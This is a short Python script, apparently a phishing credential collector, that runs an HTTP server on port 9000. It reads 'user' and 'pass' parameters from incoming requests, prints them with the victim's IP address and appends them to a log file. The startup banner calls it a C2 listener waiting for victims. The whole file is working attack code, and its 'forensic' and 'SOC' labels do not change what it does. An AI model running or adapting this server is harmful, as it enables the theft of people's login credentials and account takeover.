from http.server import BaseHTTPRequestHandler, HTTPServer
import urllib.parse
import datetime

class ManejadorPhishing(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        
        ruta_parseada = urllib.parse.urlparse(self.path)
        parametros = urllib.parse.parse_qs(ruta_parseada.query)
        
        if 'user' in parametros and 'pass' in parametros:
            usuario = parametros['user'][0]
            password = parametros['pass'][0]
            hora = datetime.datetime.now().strftime("%H:%M:%S")
            ip_victima = self.client_address[0]
            
            print(f"\n\033[91m[!] ALERTA CRÍTICA - {hora}\033[0m")
            print(f"\033[93m[+] IP Víctima:\033[0m {ip_victima}")
            print(f"\033[92m[+] Credenciales:\033[0m {usuario} : {password}")
            print("\033[91m" + "-"*40 + "\033[0m")
            
            with open("evidencia_forense.log", "a") as f:
                f.write(f"[{hora}] IP: {ip_victima} | User: {usuario} | Pass: {password}\n")

    def log_message(self, format, *args):
        pass

if __name__ == "__main__":
    print("\033[96m[*] Servidor C2/SOC de escucha iniciado en puerto 9000...\033[0m")
    print("\033[96m[*] Esperando que las víctimas ingresen datos...\033[0m")
    HTTPServer(('0.0.0.0', 9000), ManejadorPhishing).serve_forever()
